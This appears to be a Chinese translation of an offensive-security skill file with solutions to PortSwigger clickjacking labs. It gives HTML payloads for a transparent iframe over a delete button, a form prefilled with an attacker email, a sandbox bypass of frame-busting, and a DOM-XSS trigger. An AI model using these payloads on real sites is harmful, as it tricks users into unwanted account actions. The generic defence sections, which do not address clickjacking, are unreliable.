---
name: Clickjacking — Complete Deep Dive
title: 点击劫持 —— 完整深度剖析
description: 完整的 PortSwigger 深度剖析，包含针对每种实验变体的精确 Payload，涵盖零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/clickjacking/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 点击劫持 —— 完整深度剖析

> **深度剖析实验手册** —— 覆盖每种 PortSwigger 实验变体，包含精确 Payload、
> 绕过技术与零日扩展。难度：🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- 备考 BSCP（Burp Suite Certified Practitioner）认证
- 针对真实目标测试这些漏洞类别
- 漏洞赏金狩猎 —— 这些精确技术能发现真实漏洞
- 构建漏洞利用链

## 前置条件
- Burp Suite Professional（Community 版在多数场景可用）
- 已配置代理的浏览器
- 用于 OOB 测试的 Burp Collaborator 或 interactsh


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 模糊测试过滤器、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：带 CSRF 令牌的基础场景 🟢 学徒
```html
<style>iframe{position:relative;width:500px;height:700px;opacity:0.0001;z-index:2;}div{position:absolute;top:495px;left:60px;z-index:1;}</style>
<div>Click me</div>
<iframe src="https://TARGET/my-account"></iframe>
```
将诱饵按钮精确覆盖在“Delete account”按钮之上。
---

### 实验 2：表单输入由 URL 预填充 🟢 学徒
```html
<iframe src="https://TARGET/my-account?email=attacker@evil.com"></iframe>
```
URL 参数会预填充邮箱字段。受害者在不知情的情况下点击“Update”。
---

### 实验 3：Frame buster 脚本 🟡 从业者
```html
<iframe sandbox="allow-forms" src="https://TARGET/my-account"></iframe>
```
`sandbox` 属性会阻止 JavaScript 的 frame-busting，但允许表单提交。
---

### 实验 4：触发基于 DOM 的 XSS 🟡 从业者
```html
<iframe src="https://TARGET/feedback?name=<img src=1 onerror=print()>&email=a@a.com&subject=a&message=a"></iframe>
```
---

### 实验 5：多步骤 🟡 从业者
为多步骤确认流程准备两个重叠的按钮。第一次点击确认，第二次点击执行。


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建用于掩盖通用攻击模式的 WAF 规则。

## 零日研究方法论
当标准技术不奏效时：
1. **识别过滤器**：哪些字符/模式被阻止？
2. **研究绕过**：在 GitHub、Twitter、PortSwigger Research 上搜索新技术
3. **大量模糊测试**：使用带自定义字符集/标签列表的 Burp Intruder
4. **串联漏洞**：将两个中危发现组合成一个严重发现
5. **检查编码层**：URL、HTML 实体、Unicode、双重编码、XML 实体


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对漏洞类别的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基础字符串匹配型 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行清洗并严格类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [PortSwigger 全部实验](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/clickjacking/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
